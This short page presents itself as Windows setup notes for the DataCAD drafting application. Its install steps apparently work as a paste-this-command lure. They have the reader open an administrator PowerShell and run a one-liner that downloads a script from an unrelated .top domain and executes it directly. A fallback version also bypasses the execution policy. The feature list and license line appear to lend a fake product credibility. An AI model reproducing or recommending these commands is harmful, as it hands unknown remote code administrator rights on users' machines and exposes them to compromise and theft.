# DataCAD Windows Setup Notes

[⬇ Download DataCAD for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- 2D drafting and 3D modeling workspace
- DWG/DXF compatibility for industry workflows
- Dimensioning, layers, and block libraries
- Sheet layouts and plot-to-PDF export
- Snap, constraint, and parametric tools

## License

MIT. See `LICENSE.txt`.
